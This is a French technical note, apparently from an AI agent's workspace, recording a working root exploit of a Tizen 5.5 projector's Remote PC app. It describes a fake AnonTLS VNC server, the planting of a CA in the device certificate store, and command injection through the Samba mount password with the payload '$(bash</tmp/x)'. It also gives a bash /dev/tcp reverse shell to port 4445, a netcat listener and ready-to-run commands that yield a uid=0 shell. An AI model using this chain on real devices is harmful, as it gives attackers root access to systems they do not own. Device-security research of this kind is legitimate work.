# 01 — Remote PC : VNC Samsung factice + injection Samba

Application cible : `org.tizen.remotepc` (Remote PC), lancée par
`app_launcher -s org.tizen.remotepc` (via `tvrun.py`).

## 1. Protocole VNC Samsung (observé)

Le client Remote PC de Tizen 5.5 n'est pas un VNC standard :

- **Type de sécurité 18 = AnonTLS** (pas VeNCrypt).
  - Après avoir annoncé `18`, le client lance **TLS directement** : ne RIEN envoyer
    d'autre avant le handshake TLS (envoyer une version ou une liste de types avant TLS
    = octets parasites → échec `SSL_connect` → crash du client).
  - TLS 1.2, certificat auto-signé (`CN=192.168.10.4`, RSA2048/sha256).
    Le vérificateur du client est bogué (preverify_ok=0 déclenche un canari) : il faut
    **ajouter notre CA** au magasin du projecteur.
- **Après TLS** : le client relit une liste de types de sécurité.
  - serveur : `count=1, type=1 (None)`
  - client : `01` → serveur : SecurityResult 4 octets = 0
  - client : ClientInit `01` → serveur : ServerInit (640×480, raw)
  - boucle RFB : SetPixelFormat(0), SetEncodings(2), FBURequest(3), KeyEvent(4),
    PointerEvent(5), ClientCutText(6)
- Serveur factice de travail : `/tmp/fakevnc24.py` → `/tmp/fakevnc25.py`
  - log : `/tmp/fakevnc.log`, bind 0.0.0.0:5900
  - version "stable" : ServerInit + réponses FBU raw 640×480 + timeouts longs.

### Certificat / CA

- `/tmp/vnccert.pem` : TLS1.2, CN=192.168.10.4, RSA2048/sha256.
- CA déployée sur le projecteur : `/opt/etc/ssl/certs/1e19e451.0`
  (dir 777, /opt est sur eMMC mmcblk0p21 rw). `subject_hash = 1e19e451`.
  **À supprimer après usage.**
- Sans cette CA, le callback de vérification (buggé) fait un canari écrasé → abort du
  client.

## 2. Profil Remote PC

- DB sqlite : `/home/owner/apps_rw/org.tizen.remotepc/data/remotepc_profiles.db`
  (copiée dans /tmp avant lecture).
- Ligne : `Root | 192.168.10.4 | VNC | test` (username = `test`).
- **Mot de passe** (clé SecureStorage `RemotePCPassword`) = **le payload**.
  C'est lui qui sera injecté dans la ligne de montage Samba.

## 3. Le bouton « Shared Folder »

- Bouton visible **seulement à l'ouverture de l'app, avant connexion**.
- En session, cliquer « Shared Folder » :
  1. `vnc client GetSambaKey` → `SAMBA_ALLOWED`
  2. manager « VNC Samba mount » → uilauncher `Samba::Connect()`
  3. lit `RemotePCPassword` du SecureStorage
  4. `smb2_scan_init(host, user, pass)` : scan SMB — il faut un **serveur SMB joignable
     avec IPC$** (smbd sur la passerelle + règle ufw 445 depuis 192.168.10.242).
     Sans SMB : `Failed to connect to IPC$` → `Samba not allowed.` → popup.
  5. `Samba::Connect` construit les credentials puis
     `PS_Mount_Cifs()` → `mount.smb.sh` → `bash -c` (root)
     avec `-o ro,nosuid,noexec,nodev,credentials=…,vers=2.1 //<host>/<share> /opt/usr/home/owner/content/smb/<share>`

## 4. L'injection

- `read_credentials` fait un `join_by ,` **non quoté** : les **espaces** du mot de passe
  deviennent des virgules → **le payload ne doit pas contenir d'espace**.
- Payload retenu (13 caractères) : `$(bash</tmp/x)`
- `/tmp/x` (écrit par sdk, chmod 644) :
  `bash -i >& /dev/tcp/192.168.10.4/4445 0>&1 &`
- Bash lit le script sur stdin → contourne le refus Tizen des scripts non signés
  (`[uep][bash] the file is NOT signed!!`).
- Côté passerelle : `nc -lvnp 4445` dans un **PTY** (sinon on ne peut pas envoyer de
  commandes : le stdin n'est pas relié).
- Résultat : shell **uid=0, context=System::Privileged**.

## 5. Commandes utiles

```bash
# passerelle (192.168.10.4)
systemctl restart smbd
ss -ltn | grep -E ':5900|:4445|:445'
# listener root en PTY
nc -lvnp 4445
# injecter /tmp/x sur le projecteur (uid 901)
cd /root/.openclaw/workspace/projects/lsp9t-fw
python3 tvrun.py 'printf %s "bash -i >& /dev/tcp/192.168.10.4/4445 0>&1 &" > /tmp/x; chmod 644 /tmp/x'
# ouvrir Remote PC (puis clic "Shared Folder" à l'écran)
python3 tvrun.py 'app_launcher -s org.tizen.remotepc'
```

## 6. Outils de diagnostic utilisés

- Sniffers : `/tmp/sniff5900.py` (AF_PACKET), `/tmp/l445.py` (listener 445), `/tmp/sniff445.py`
- Vrai protocole : voir historique complet dans `memory/2026-12-26.md` (sections Remote PC).
